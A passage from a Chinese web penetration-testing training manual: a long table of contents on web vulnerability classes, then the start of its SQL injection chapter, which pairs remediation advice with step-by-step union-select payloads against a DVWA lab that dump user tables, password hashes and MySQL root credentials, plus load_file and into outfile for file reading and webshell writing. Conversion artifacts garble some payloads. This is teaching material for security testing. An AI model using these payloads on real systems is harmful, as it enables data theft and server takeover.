---
created: 2026-05-01T23:57
updated: 2026-12-05T23:26
---
# WEB 常见漏洞

作者 moonsec 

暗月全栈渗透测试培训文档 

博客 www.moonsec.com 

暗月全栈渗透测试 

# WEB 常见漏洞..

# 1. SQL 注入漏洞.. 11

1.1. 与 mysql 注入的相关知识.. .12 

1.2. SQL 注入原理. 15 

1.3. 判断是否存在注入.. .16 

1.4. 三种 sql 注释符.. .16 

1.5. 注入流程.. .16 

1.6. SQL 注入分类.. .16 

1.7. 接受请求类型区分.. .. 16 

1.8. 注入数据类型的区分. 17 

1.9. SQL 注入常规利用思路： .17 

1.10. 手工注入常规思路： 17 

1.11. SQL 详细注入过程. .17 

1.12. union 联合注入原理. .18 

1.13. union 联合注入攻击.. .. 22 

1.13.1. 判断 SQL 注入.. .23 

1.13.2. 判断字段数.. .23 

1.13.3. 联合查询注入获取敏感信息. .. 24 

1.13.4. 联合查询注入通过 information_schema 获取表.. .. 26 

1.13.5. 联合查询注入通过 information_schema 获取字段................27 

1.13.6. 通过联合查询表里的内容.. .. 27 

1.14. boolean 布尔型盲注入.. .28 

1.14.1. 判断盲注入.. .. 28 

1.15. boolean 布尔型注入攻击.. .29 

1.15.1. 布尔型盲注入获取数据库敏感信息. .. 30 

1.16. 在黑盒模式下布尔型注入.. .32 

1.16.1. 布尔型忙注入查询长度.. .. 32 

1.17. 报错注入.. .37 

1.17.1. 从代码中分析 SQL 报错注入.. .. 38 

1.17.2. SQL 报错注入攻击... .38 

1.17.3. 报错注入获取数据库敏感信息. .39 

# 1.18. 在黑盒模式下的报错注入. .. 40

1.18.1. 报错注入得到库名. .40 

1.18.2. 报错注入获取 mysql 账号和密码.. .40 

1.18.3. 报错注入获取表名.. .. 40 

1.18.4. 报错注入获取字段. .41 

1.18.5. 报错注入获取某表某段内容.. .44 

# 1.19. SQL 注入进阶. .. 45

1.19.1. 时间注入.. .45 

1.19.2. 时间注入代码分析.. .46 

1.19.3. 堆叠注入.. .48 

1.19.4. 堆叠注入代码分析.. .49 

1.19.5. 堆叠注入的利用. .49 

1.19.6. 二次注入攻击.. .50 

1.19.7. 二次注入代码分析.. .. 51 

1.19.8. 黑盒环境下进行二次注入测试.. .. 54 

1.19.9. 宽字节注入... .. 56 

1.19.10. 宽字节注入代码分析.. .. 57 

1.19.11. 黑盒环境下的宽字节攻击. .. 57 

1.19.12. COOKIE 注入.. .58 

1.19.13. COOKIE 注入代码分析.. .. 58 

1.19.14. 黑盒环境下的 cookie 注入攻击.. .. 59 

1.19.15. base64 编码注入. .61 

1.19.16. 在代码中分析 base64 注入.. .. 61 

1.19.17. 黑盒环境下对 base64 编码进行注入.. .62 

1.19.18. xff 注入攻击.. .. 64 

1.19.19. xff 注入代码分析.. .. 64 

1.19.20. 在黑盒环境下 xff 注入攻击.. .. 64 

# 1.20. SQL 注入绕过技术. .. 65

1.20.1. 空格字符绕过. .65 

1.20.2. 大小写绕过. .66 

1.20.3. 浮点数绕过注入.. .66 

1.20.4. NULL 值绕过. .. 67 

1.20.5. 引号绕过.. .67 

1.20.6. 添加库名绕过. .. 68 

1.20.7. 去重复绕过.. .69 

1.20.8. 反引号绕过.. .69 

1.20.9. 脚本语言特性绕过. .69 

1.20.10. 逗号绕过. .. 70 

1.20.11. substr 截取字符串. .70 

1.20.12. min 截取字符串.. .71 

1.20.13. 使用 join 绕过.. .71 

1.20.14. like 绕过.. .72 

1.20.15. limit offset 绕过. .72 

1.20.16. or and xor not 绕过. .72 

1.20.17. ascii 字符对比绕过. .. 74 

1.20.18. 等号绕过. .. 74 

1.20.19. 双关键词绕过. .75 

1.20.20. 二次编码绕过. .75 

1.20.21. 多参数拆分绕过. .77 

1.20.22. 使用生僻函数绕过. .. 78 

1.20.23. 分块传输绕过. .. 78 

1.21. 信任白名单绕过. .. 82 

1.22. 静态文件绕过. .83 

1.23. pipline 绕过注入.. .. 83 

1.24. 利用 multipart/form-data 绕过.. .. 85 

1.25. order by 绕过. .. 85 

1.26. http 相同参数请求绕过. .. 86 

1.27. application/json 或者 text/xml 绕过. .. 86 

1.28. 运行大量字符绕过. .87 

1.29. 花扩号绕过.. .. 88 

1.30. 使用 ALL 或者 DISTINCT 绕过.. .. 89 

1.31. 换行混绕绕过. .. 90 

1.32. 编码绕过.. .. 91 

1.33. HTTP 数据编码绕过. .. 92 

1.33.1. url 编码绕过. .93 

1.33.2. Unicode 编码绕过. .. 94 

1.34. union select 绕过.. .. 94 

# 2. 文件上传漏洞.. .95

2.1. 描述.. .. 95 

2.2. 危害.. .. 96 

2.3. 有关文件上传的知识.. .. 96 

2.4. 文件上传的攻击方法.. .. 97 

# 2.5. 常见的网站文件后缀名. .. 97

2.5.1. 任意文件上传漏洞.. .. 98 

2.5.2. 任意文件上传代码分析.. .. 98 

2.5.3. 绕过前端 js 检测上传.. .. 99 

2.5.4. 绕过 js 检测方法. ..100 

2.5.5. 前端 js 检测后缀代码分析.. ..100 

2.5.6. 绕过 contnet-type 检测上传.. ..101 

2.5.7. 分析 content-type 漏洞代码.. ..101 

2.5.8. content-type 检测上传攻击.. ..101 

2.5.9. 绕过黑名单上传... ..102 

2.5.10. 黑名单代码分析.. ..102 

2.5.11. 绕过黑名单上传的攻击.. ..103 

2.5.12. htaccess 重写解析绕过上传.. ..104 

2.5.13. 黑名单上传代码分析.. ..105 

2.5.14. htaccess 重写解析攻击. ..105 

2.5.15. 大小写绕过上传.. ..106 

2.5.16. 黑名单大小写绕过代码分析.. ..106 

2.5.17. 黑名单大小写绕过攻击... ..107 

2.5.18. 空格绕过上传.. ..107 

2.5.19. 空格绕过上传代码分析.. ..108 

2.5.20. 空格绕过上传攻击. ..108 

2.5.21. 利用 windows 系统特征绕过上传.. ..108 

2.5.22. windows 系统特征绕过漏洞分析源码. ..109 

2.5.23. windows 系统特征绕过攻击.. ..109 

2.5.24. NTFS 交换数据流::$DATA 绕过上传.. ..109 

2.5.25. NTFS 交换数据流::$DATA 代码分析.. .. 110 

2.5.26. NTFS 交换数据流::$DATA 攻击绕过上传. .. 110 

2.5.27. 利用 windows 环境的叠加特征绕过上传. . 111 

2.5.28. 黑名单源码分析.. 111 

2.5.29. 利用 windows 环境的叠加特征绕过上传攻击.. . 111 

2.5.30. 双写后缀名绕过上传. .. 112 

2.5.31. 文件上传双写绕过漏洞分析.. .. 113 

2.5.32. 文件上传双写绕过攻击.. .. 113 

2.5.33. 目录可控 $\% 0 0$ 截断绕过上传.. . 113 

2.5.34. 上传参数目录可控代码分析.. . 114 

2.5.35. 文件上传参数目录可控攻击. .. 114 

2.5.36. 目录可控 POST 绕过上传.. .. 114 

2.5.37. 目录可控 post 上传代码分析.. . 115 

2.5.38. 目录可控上传攻击. . 115 

2.5.39. 文件头检测绕过上传. . 116 

2.5.40. 文件头检测上传代码分析.. .. 116 

2.5.41. 文件头检测绕过传攻击方法. . 117 

2.5.42. 图片检测函数绕过上传.. . 119 

2.5.43. 绕过图片二次渲染上传.. ..120 

2.5.44. 图片二次渲染分析代码.. ..120 

2.5.45. 绕过图片二次渲染攻击。.. ..121 

2.5.46. 文件上传条件竞争漏洞绕过. ..122 

2.5.47. 文件上传条件竞争源码分析.. ..122 

2.5.48. 文件上传条件竞争攻击方法. ..123 

2.5.49. 文件名可控绕过上传. ..124 

2.5.50. 文件名控代码分析.. ..124 

2.5.51. 文件名控可控攻击方法.. .125 

2.5.52. 数组绕过上传.. ..126 

2.5.53. 数组绕过代码分析.. .127 

2.5.54. 数组绕过攻击方法. .127 

2.5.55. 文件上传其他漏洞.. .129 

2.6. 文件上传漏洞通用检测方法. ..129 

2.7. 文件上传的防御方法. .131 

2.8. 文件上传的攻击方法. .132 

3. XSS 漏洞.. .132 

3.1. xss 漏洞介绍.. .132 

3.2. XSS 攻击的危害包括.. .133 

3.3. xss 防御.. .133 

3.4. xss 漏洞的类型. .133 

3.4.1. 反射型 XSS.. ..133 

3.4.2. 反射型 xss 代码分析.. ..134 

3.4.3. 存储型 xss... ..134 

3.4.4. 存储型 xss 代码分析.. ..135 

3.4.5. dom 型 xss... ..136 

3.4.6. DOM 型 xss 代码分析.. ..137 

3.5. xss 测试语句.. ..138 

3.6. xss 攻击语句.. ..138 

3.7. xss 常见利用.. .143 

3.8. 加载远程攻击的 paylod.. ..144 

3.9. 搭建 xss 漏洞利用平台.. ..144 

3.10. 利用 xss 平台盗取 cookie 登录. ..147 

3.11. xss 编码绕过.. .150 

3.11.1. gpc 过滤字符.. ..150 

3.11.2. 过滤 alert.. ..150 

3.11.3. 过滤标签. ..151 

3.11.4. ascii 编码.. ..151 

3.11.5. url 编码.. ..151 

3.11.6. JS 编码.. ..151 

3.11.7. HTML 编码.. ..152 

3.11.8. base64 编码. .152 

3.12. xss 实战.. .152 

3.13. 反射型 xss 挖掘. .152 

3.14. 反射型 xss 挖掘与利用. ..152 

3.15. 反射型 xss 漏洞源码分析.. .154 

3.16. 反射型 xss 攻击. .154 

3.17. 存储型 xss 漏洞挖掘.. .155 

3.18. 存储型 xss 漏洞分析.. ..155 

3.19. 存储型 xss 攻击.. .156 

3.20. dom 型 xss 漏洞挖掘. ..157 

3.21. dom 型 xss 漏洞代码. .157 

3.22. dom 型 xss 攻击.. ..157 

3.23. xss 进阶实战.. ..158 

3.23.1. 例子 1 domxss 漏洞挖掘. ..158 

3.23.2. 例子 2 xss 反射性漏洞.. ..159 

3.23.3. 例子 3 xss 反射性漏洞.. ..159 

3.23.4. 例子 3 dom 反射性漏洞.. ..160 

3.24. xss 项目实战挖掘 cms xss 漏洞.. .161 

3.24.1. 反射型 xss 漏洞一.. ..162 

3.24.2. 反射型 xss 漏洞二. ..163 

4. 文件包含漏洞.. .164 

4.1. 文件包含漏洞描述. ..164 

4.2. 常见文件包含函数.. .164 

4.3. 文件包含漏洞代码分析.. ..165 

4.4. 文件包含漏洞的利用方法. ..165 

4.5. 本地包含文件.. ..165 

4.5.1. 文件包含/etc/passwd.. ..165 

4.5.2. 文件包含图片.. ..165 

4.5.3. 包含日志文件 getshell. ..166 

4.5.4. 包含环境变量 getshell. .166 

4.5.5. phpinfo 文件包含临时文件. ..167 

4.6. 伪协议.. ..174 

4.6.1. php://input.. ..175 

4.6.2. file:// 访问本地文件.. ..175 

4.6.3. php://... ..176 

4.7. 文件包含常用路径. ..179 

4.8. 包含远程文件. .180 

4.9. 文件包含截断攻击. .181 

4.9.1. 文件包含 $\% 0 0$ 截断.. .181 

4.9.2. 超长文件包含截断. ..182 

4.9.3. 远程包含截断.. .184 

4.10. 文件包含漏洞防御方案.. .185 

5. 命令执行漏洞.. .185 

5.1.1. 命令执行漏洞描述. ..185 

5.1.2. 命令执行漏洞危害. .186 

5.1.3. 命令执行漏洞代码分析.. ..186 

5.1.4. 命令执行漏洞攻击. ..186 

5.1.5. 命令执行漏洞外通信技巧.. ..188 

5.1.6. 命令执行漏洞 nc 反弹 shell. ..191 

5.1.7. 命令执行漏洞防御... ..193 

# 6. 代码执行漏洞.. .193

6.1. 代码执行漏洞描述. ..193 

6.2. 代码执行常见函数. ..193 

6.3. 代码执行漏洞例子.. .194 

6.3.1. 动态代码执行漏洞.. ..194 

6.3.2. eval 代码执行漏洞. . 194 

6.3.3. 正则代码执行漏洞. ..194 

6.3.4. 代码执行的攻击方法.. ..195 

# 6.4. 代码执行的防御方法.. ..195

# 7. CSRF 漏洞.. . 195

7.1. csrf 漏洞描述. ..195 

7.2. csrf 漏洞攻击原理. ..195 

7.3. CSRF 漏洞攻击. .. 196 

7.4. CSRF 防御方案. .. 199 

# 8. JSONP 漏洞. . 199

8.1. JSONP 描述.. . 199 

8.2. JSONP 原理.. . 199 

8.3. jsonp 漏洞攻击方法. . 200 

8.4. jsonp 漏洞攻击案例. . 200 

8.5. 构造 jsonp 攻击代码.. . 202 

8.6. jsonp 防御方案.. . 203 

# 9.CORS 跨域资源共享漏洞. .203

9.1. cors 跨域资源共享. . 203 

9.2. CORS 漏洞解析. .204 

9.3. cors 跨域资源漏洞攻击.. .. 204 

9.4. CORS跨域资源共享攻击利用. ..205 

9.5. 防御方案.. ..207 

# 10. 越权漏洞.. .207

10.1. 越权漏洞描述. ..207 

10.2. 越权漏洞的分类.. ..207 

10.2.1. 平行越权（水平越权） ..207 

10.2.2. 水平越权代码分析.. ..208 

10.3. 垂直越权漏洞.. .208 

10.3.1. 垂直越权漏洞利用. ..208 

10.3.2. 垂直越权代码分析.. ..210 

10.4. 越权漏洞修复方案. .. 211 

11. SSRF 漏洞.. .212 

11.1. SSRF 漏洞描述.. ..212 

11.2. SSRF 漏洞原理. ..212 

11.3. SSRF 漏洞代码分析. ..212 

11.4. SSRF 漏洞攻击.. ..213 

11.5. SSRF 支持的协议. ..214 

11.6. SSRF 漏洞防御方案. ..214 

12. 反序列化漏洞.. .215 

12.1. 序列化与反序列化.. .215 

12.2. 序列化.. ..215 

12.3. 反序列化. ..218 

12.4. 反序列化里的魔法函数. ..219 

12.5. 魔术方法实例.. ..220 

12.6. 反序列化漏洞案例测试. ..221 

12.7. 反序列化漏洞防御. .223 

13. 任意文件读取与下载漏洞.. .224 

13.1. 任意文件读取与下载漏洞描述. ..224 

13.2. 任意文件读取与下载代码分析... .224 

13.3. 任意文件读取与下载攻击. ..224 

13.4. 常见的敏感文件. .225 

13.5. 任意文件读取与下载防御. .226 

14. 目录遍历漏洞.. .226 

14.1. 目录遍历漏洞描述. ..226 

14.2. 目录遍历代码分析. ..227 

14.3. WEB 目录遍历攻击.. . 227 

14.4. 中间件目录遍历攻击.. .227 

14.5. 目录遍历防御方案. .227 

15.URL 重定向及跳转漏洞. . 228 

15.1. URL 重定向及跳转漏洞描述. ..228 

15.2. URL 重定向及跳转漏洞代码分析.. ..228 

15.3. URL 重定向跳转攻击. .228 

15.4. url 重定向跳转防御.. ..229 

# 16. XXE 漏洞.. .229

16.1. xxe 漏洞描述. . 229 

16.2. xxe 漏洞代码分析 1.. . 231 

16.3. xxe 漏洞代码分析 2.. . 232 

16.4. xxe 漏洞的攻击. . 232 

16.4.1. 有回显. ..232 

16.4.2. 没回显. ..234 

16.5. xxe 防御方案. . 235 

# 17. xpath 注入漏洞.. . 236

17.1. xpath 注入漏洞描述. . 236 

17.2. xpath 注入代码分析.. .. 236 

17.3. xpath 注入攻击.. .. 237 

17.4. xpath 注入防御方案. .. 238 

# 18. cookie 登录绕过漏洞. . 238

18.1. cookie 登录绕过漏洞.. . 238 

18.2. cookie 的用途.. .. 238 

18.3. cookie 登录绕过代码分析.. .. 239 

18.4. cookie 登录绕过攻击.. . 239 

18.5. cookie 登录绕过防御.. .. 240 

# 19. session 身份绕过漏洞. . 241

19.1. session 身份绕过描述. . 241 

19.2. session 的作用. . 241 

19.3. session 身份绕过漏洞代码分析.. . 241 

19.4. session 身份绕过漏洞攻击. . 243 

19.5. session 身份绕过防御.. . 243 

# 20. 伪随机码漏洞. .243

20.1. 伪随机码漏洞描述. .243 

20.2. 短信验证码漏洞代码分析.. ..244 

20.3. 伪随机验证码攻击. .244 

20.4. 伪随机数防御方案. ..246 

21. 密码找回漏洞. .246 

21.1. 密码找回漏洞描述. .246 

21.2. 密码找回漏洞代码分析.. .246 

21.3. 密码找回攻击.. .247 

21.4. 密码找回防御方案. .248 

22. 关注... ..248 

23. 培训网站.. .249 

# 1. SQL 注入漏洞

# 漏洞描述

Web 程序代码中对于用户提交的参数未做过滤就直接放到 SQL 语句中执行，导致参数中的特殊字符打 破了 SQL 语句原有逻辑，黑客可以利用该漏洞执行任意 SQL 语句，如查询数据、下载数据、写入 webshell 、执行系统命令以及绕过登录限制等。 

# 测试方法

在发现有可控参数的地方使用 sqlmap 进行 SQL 注入的检查或者利用，也可以使用其他的 SQL 注入 工具，简单点的可以手工测试，利用单引号、 and 1=1 和 and 1=2 以及字符型注入进行判断！推荐使用 burpsuite 的 sqlmap 插件，这样可以很方便，鼠标右键就可以将数据包直接发送到 sqlmap 里面进行检 测了！ 

# 修复建议

代码层最佳防御 sql 漏洞方案：采用 sql 语句预编译和绑定变量，是防御 sql 注入的最佳方法。 

（ 1 ）所有的查询语句都使用数据库提供的参数化查询接口，参数化的语句使用参数而不是将用户输入变 量嵌入到 SQL 语句中。当前几乎所有的数据库系统都提供了参数化 SQL 语句执行接口，使用此接口可以 非常有效的防止 SQL 注入攻击。 

（ 2 ）对进入数据库的特殊字符（ ' <>&*; 等）进行转义处理，或编码转换。 

（ 3 ）确认每种数据的类型，比如数字型的数据就必须是数字，数据库中的存储字段必须对应为 int 型。 

（ 4 ）数据长度应该严格规定，能在一定程度上防止比较长的 SQL 注入语句无法正确执行。 

（ 5 ）网站每个数据层的编码统一，建议全部使用 UTF-8 编码，上下层编码不一致有可能导致一些过滤 模型被绕过。 

（ 6 ）严格限制网站用户的数据库的操作权限，给此用户提供仅仅能够满足其工作的权限，从而最大限度 的减少注入攻击 

对数据库的危害。 

（ 7 ）避免网站显示 SQL 错误信息，比如类型错误、字段不匹配等，防止攻击者利用这些错误信息进行 一些判断。 

# 1.1. 与 mysql 注入的相关知识

在 mysql5版本以后，mysql默认在数据库中存放在一个叫 infomation_schema里面 这个库里面有很多表 重点是这三个表 columns 、tables、SCHEMATA 表字段 CHEMA_NAME 记录着库的信息 

![](image_渗透测试手册WEB安全漏洞/53effea42e6fef3eceebb2b02932e112c544e030c694218d6f72268dc1fa8ea4.jpg)


tables 表字段 TABLE_SCHEMA 、TABLE_NAME 分别记录着库名和表名 

![](image_渗透测试手册WEB安全漏洞/9e95c82abc2dfbd568385c61e62ca3eb9b1a178fbc6787b850a5a7f674c51476.jpg)


columns存储该用户创建的所有数据库的库名、标名和字段名。 

COLUMNs @information_schema (localhost 3306)-表 

![](image_渗透测试手册WEB安全漏洞/7e3a7103ae4d3313abb8d11a624ce7f3942cf0b53fb4ec4653603a7520b4c7b0.jpg)


通过 infomation_schema 查询 www_dvwa_com 库里所有的表和字段 

select * from information_schema.`COLUMNS` where TABLE_SCHEMA='www_dvwa_com' 

![](image_渗透测试手册WEB安全漏洞/db3b840dca03b58e01b7995809b5a93db0450422f55574a751653598b8358205.jpg)


数 据 库 . 表 名 这 种 查 询 方 法 是 指 定 某 个 数 据 库 某 个 表 `` 这 个 符 号 可 以 忽 略 不 用 

![](image_渗透测试手册WEB安全漏洞/b6c29c3616def1ea21ee01cc703f4389667f945a958087de0e4ed3a8193eaf4b.jpg)


查询某个库某个表的字段可以这样查询 

```sql
select * from information_schema.COLUMNS where TABLE_schema='www_dvwa_com' and TABLE_NAME='users' 
```

![](image_渗透测试手册WEB安全漏洞/fdaccd332df15384cc4b0644cc449fe4fa7d3fa592622367d50d26cc6c91c247.jpg)


# 1.2. SQL 注入原理

SQL注入漏洞的产生需要满足以下两个条件 

参数用户可控：从前端传给后端的参数内容是用户可以控制的 

参数带入数据库查询：传入的参数拼接到 SQL语句，且带入数据库查询。 

当用户传入参数为 1'的时候,在数据库执行如下所示。 

```sql
select * from users where id=1' 
```

此 SQL语句不符合语法规则就会报错。 

```txt
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ’’ at line 1 
```

当用户传入参数为 1 and 1=1 时 

```sql
select * from users where id=1 and l=1 
```

因为 1=1为真 $\mathrm { i d } { = } 1$ 也是真 and两边均为真 所以页面会返回 id=1的结果。 

如果用户传入参数为 1 and 1=2时 

因为 1=2 为假 id=1为真 and 两边有一个为假，所以页面返回与 id=1不一样的结果。 

由此可以初步判断存在 SQL注入漏洞，攻击者可以进一步拼接 SQL 攻击语句，进行攻击，致使信息泄露， 

甚至获取服务器权限。 

# 1.3. 判断是否存在注入

回显是指页面有数据 信息返回 

$$
i d = 1 a n d 1 = 1
$$

$$
i d = 1 \text {a n d} l = 2
$$

$$
i d = 1 o r 1 = 1
$$

$$
i d = ^ {\prime} 1 ^ {\prime} o r ^ {\prime} 1 ^ {\prime} = ^ {\prime} 1 ^ {\prime}
$$

$$
i d = ^ {\prime \prime} 1 ^ {\prime \prime} o r ^ {\prime \prime} 1 ^ {\prime \prime} = ^ {\prime \prime} 1 ^ {\prime \prime}
$$

无回显是指 根据输入的语句 页面没有任何变化,或者没有数据库中的内容显示到网页中. 

# 1.4. 三种 sql 注释符

# 单行注释 注意与 url中的#区分，常编码为%23 

--空格 单行注释 注意为短线短线空格 

/*（）*/ 多行注释 至少存在俩处的注入 /**/常用来作为空格 

# 1.5. 注入流程

是否存在注入并且判断注入类型 

判断字段数 order by 

确定回显点 union select 1,2 

查询数据库信息 @@version @@datadir 

查询用户名，数据库名 user() database() 

文件读取 union select 1,load_file('C:\\wondows\\win.ini')# 

写入 webshell select..into outfile... 

补充一点，使用 sql注入遇到转义字符串的单引号或者双引号，可使用 HEX编码绕过 

# 1.6. SQL 注入分类

SQL 注入分类：按 SQLMap中的分类来看，SQL 注入类型有以下5 种： 

UNION query SQL injection（可联合查询注入） 

Stacked queries SQL injection（可多语句查询注入）堆叠查询 

Boolean-based blind SQL injection （布尔型注入） 

Error-based SQL injection（报错型注入） 

Time-based blind SQL injection（基于时间延迟注入） 

# 1.7. 接受请求类型区分

# GET 注入

GET请求的参数是放在 URL里的，GET请求的 URL传参有长度限制 中文需要 URL编码 

# POST 注入

POST请求参数是放在请求body里的，长度没有限制 

# COOKIE 注入

cookie参数放在请求头信息，提交的时候 服务器会从请求头获取 

# 1.8. 注入数据类型的区分

# int 整型

select * from users where id=1 

# sting 字符型

select $^ *$ from users where username='admin' 

# like 搜索型

select $^ *$ from news where title like '%标题%' 

# 1.9. SQL 注入常规利用思路：

1、寻找注入点，可以通过 web 扫描工具实现 

2、通过注入点，尝试获得关于连接数据库用户名、数据库名称、连接数据库用户权限、操作系统信息、 数据库版本等相关信息。 

3、猜解关键数据库表及其重要字段与内容（常见如存放管理员账户的表名、字段名等信息） 

3.1 还可以获取数据库的 root账号 密码—思路 

4、可以通过获得的用户信息，寻找后台登录。 

5、利用后台或了解的进一步信息。 

# 1.10. 手工注入常规思路：

1.判断是否存在注入，注入是字符型还是数字型 

2.猜解 SQL 查询语句中的字段数 order by N 

3.确定显示的字段顺序 

4.获取当前数据库 

5.获取数据库中的表 

6.获取表中的字段名 

7.查询到账户的数据 

# 1.11. SQL 详细注入过程

猜数据库： 

1' union select 1,database() 

payload利用另一种方式： 

```txt
1'union select user(),database() version() 
```

得到数据库名：dvwa 

PS：union 查询结合了两个 select 查询结果，根据上面的 order by语句我们知道查询包含两列，为了能 够现实两列查询结果，我们需要用 union 查询结合我们构造的另外一个 select.注意在使用 union 查询的 时候需要和主查询的列数相同。 

猜表名： 

```txt
1' union select 1, group_concat(table_name) from information_schema_tables where table_schema =database() 
```

得到表名：guestbook,users 

```txt
group_concat 分组 
```

猜列名： 

```txt
1' union select 1, group_concat(column_name) from information_schema.columns where table_name =0x7573657273# 
```

```python
1' union select 1, group_concat(column_name) from information_schema.columns where table_name = 'users'# 
```

(用编码就不用单引号，用单引号就不用编码) 

得到列： 

```python
user_id, first_name, last_name, user, password, avatar, last_login, failed_login, id, username, password 
```

猜用户数据： 

列举出几种 payload: 

```txt
1' or 1=1 union select group_concat(user_id, first_name, last_name), group_concat password) from users # 
```

```javascript
1'union select null,concat ws(char(32,58,32),user,) from users # 
```

```javascript
1'union select null,group_concat(concat ws(char(32,58,32),user,)from users # 
```

得到用户数据： 

```txt
admin 5f4dcc3b5aa765d61d8327deb882cf99 
```

猜 root 用户：# 

```python
1'union select 1,group_concat(user, password) from mysql.user# 
```

得到 root用户信息： 

```txt
root*81F5E21E35407D884A6CD4A731AEBF6AF209E1B 
```

# 1.12. union 联合注入原理

联合查询注入是联合两个表进行注入攻击，使用关键词 union select 对两个表进行联合查询。两个表的 

字段要数要相同，不然会出现报错。 

guestbook 表有三个字段 

![](image_渗透测试手册WEB安全漏洞/7b7eead23b9a55cdd55d5e900c525a11a3eb3775cb4fffad1d8abb33e917296f.jpg)


users 有八个字段 

![](image_渗透测试手册WEB安全漏洞/92612f4d94e55314d11e7895d7317764a256fe7baa93ebade7ccdf391e298dac.jpg)


如果直接联合两个表 因为列数跟第一个表不一样 会导致出错 

![](image_渗透测试手册WEB安全漏洞/8f1271f2493e9756c91e768c7670d482f5e069759562573064a3bc03e2df1514.jpg)


# 错误

![](image_渗透测试手册WEB安全漏洞/5b28711d93f84445fd642229637e31d9dfeacfeb78f3bf37f95d8de707eb8c01.jpg)


整合的联合查询方法 

SELECT * FROM guestbook WHERE comment_id=1 union select 1,2,3 from users 

guestbook 有个三个字段 users 也需要有三个与之匹配 

![](image_渗透测试手册WEB安全漏洞/49ce82af166fd585ca6876295463142aba7c9202f1a2d4d7a84d9eb75a10f563.jpg)


这些数字可以替换成字段的名称或者函数。 

替换成函数 

SELECT $^ *$ FROM guestbook WHERE comment_id=1 union select database(),user(),version() from users 

![](image_渗透测试手册WEB安全漏洞/0db56771ffea072b4011040bedd5e3f733ad2acf256ef9d563e464800272b657.jpg)


# 字段替换成字段

SELECT $^ *$ FROM guestbook WHERE comment_id=1 union select user_id,user,password from users 

![](image_渗透测试手册WEB安全漏洞/67f2cf921a97964c4a98abe7f73bfc52389568099dc5f40c8772be88227fa38a.jpg)


如果没有加上 limit 限定条数会把所有内容查询出来，所以都会加上limit 1 限定 

SELECT $^ *$ FROM guestbook WHERE comment_id=1 union select user_id,user,password from users limit 1 

![](image_渗透测试手册WEB安全漏洞/23c42dfeba5d2e18a2deca2d1403ec5486472087277d54f3cd48c51780cd66a7.jpg)


但是只会显示第一条，因为 SELECT $^ *$ FROM guestbook WHERE comment_id=1 这个语句是存在记录的 如果 想要 admin的内容可以把 1换成其他不存在的记录，因为默认负数就表示不存在的，所以可以在数字前加 上-1即可显示第二个表的内容。 

SELECT $^ *$ FROM guestbook WHERE comment_id=-1 union select user_id,user,password from users limit 1 

![](image_渗透测试手册WEB安全漏洞/d033ee36bf00c11f8971baeee119bccfd8089db0abd581ff39a6f5db40269f98.jpg)


# 1.13. union 联合注入攻击

在上面详细的介绍了原理，现在再来分析有 SQL注入漏洞的代码，通过分析代码，更深入地了解 SQL注入 漏洞。 

![](image_渗透测试手册WEB安全漏洞/bffd5460f29fae65d29b0503a7acdf46546e98eb2d27adb151e4035e3623b248.jpg)


使用$_REQUEST直接接收 id参数，且没有进行过滤，且可以接收cookie get post这些传递方法。当传入 1的时，页面正常返回用户信息。 

![](image_渗透测试手册WEB安全漏洞/1d424d2b93c4f564f28b2f87adf017617cb2ac3d778be3255f65d73688bf34df.jpg)


如果传入 1' 语法会出现语句 You have an error in your SQL syntax;这种英文是 mysql 语法错误提示。 根据代码分析'$id'是属于字符串类型 所以在进行 SQL注入检测的时候要注意匹配字符串 

![](image_渗透测试手册WEB安全漏洞/7a97109e0c130595a440444a55d3b3e481c04fa6abd6626cba49e5f904e93080.jpg)


# 1.13.1. 判断 SQL 注入

输入 1'and ' $1 \ ' = \ '$ 页面返回用户信息 1'and $1 \ ' = \ ' 2$ 页面返回不一样的信息。基本可以确定存在 SQL注入 漏洞 

192.168.0.134/01/vulnerabilities/sqli/?id=1'and+'1'%3D'1&Submit $=$ 

![](image_渗透测试手册WEB安全漏洞/380cb7a2ccb31ef4ffbc658f96baf4f84d75bb15bf1d05ebb2feaa69b8554b9b.jpg)


$: =$ 

![](image_渗透测试手册WEB安全漏洞/a86ce633a74ad84e9d0ec95c4954983ccf41709fb788d11ee97383ae0abf648d.jpg)


# 1.13.2. 判断字段数

使用语句 order by 确定当前表的字符数 

order by 1 如果页面返回正常 字段数不少于1,order by 2 不少于2，一直如此类推直到页面出错。正确 的字段数是出错数字减少 1 

公式 order by $\mathrm { n } { - } 1$ 

1' order by $1 ^ { -- + }$ 正常 

1' order by $2 ^ { -- + }$ 正常 

$_ { 1 } '$ order by $3 ^ { -- + }$ 出错 

正常页面 

![](image_渗透测试手册WEB安全漏洞/f80b6ab39d9d0a123a8fe31e0bf0377c952a83754b4cc9e262ae1e86ea780485.jpg)


# 错误页面

![](image_渗透测试手册WEB安全漏洞/fba7f59bfa57cfd4ff4ed20a226a0e6b918ce41b867ac6468bbc5cb781d8b471.jpg)


最终确定字段数为 2 

# 1.13.3. 联合查询注入获取敏感信息

联合查询 输入 数字 查询页面是否有数字输出。输出的地方就是显示的内容但是被数字替换了。-1是让 前面的表查询的内容不存在。所以就会显示显示数字。 

![](image_渗透测试手册WEB安全漏洞/cfdd897484606f1c0747ee532df8983d069a588401576e0a0d18955e2d1994bf.jpg)


把数据替换成 mysql的函数例如 md5(1) 这会在页面返回 1的 md5加密信息。使用这个函数一般是白帽子 扫描器的匹配存在漏洞的特征码。 

![](image_渗透测试手册WEB安全漏洞/2e13c8f44a0acead8482e46a7bb0dce4dff57ab62b9c93ce7240d3e97ff66be0.jpg)


![](image_渗透测试手册WEB安全漏洞/6537e61248f8698db7272f4385268784349f99c83d8bb6308d212b284162737e.jpg)


# 网址

![](image_渗透测试手册WEB安全漏洞/6cc87860ec82b91a426d5c724700a1fc4a41b1a532cb78b19ecf6914f32c0e8c.jpg)


# Vulnerability: SQL Injection

# Home

Instructions 

Setup/Reset DB 

# Brute Force

Command Injection 

CSRF 

User ID: 

Submit 

First name:1 

Surname:c4ca4238a0b923820dcc509a6f75849b 

接着获取 mysql 版本 当前用户权限 当前数据库 

version() mysql 版本 

database() 当前数据库 

user() 当前用户名 

group_concat()分组打印字符串 

把函数直接替换数字查看页面 

-1' union select 1,version()--+ 

![](image_渗透测试手册WEB安全漏洞/f6ecc89fe9ae7ed7977f2914c93e6454cf3edb20710df46dc934e8a0c9c3bd24.jpg)


-1' union select 1,group_concat(user(),0x3A,database(),version())--+ 

![](image_渗透测试手册WEB安全漏洞/560ef5891cc79042c1293a47652afc35ac33ecb59272471605d64af9683cf4fa.jpg)


# Vulnerability: SQL Injection

Instructions 

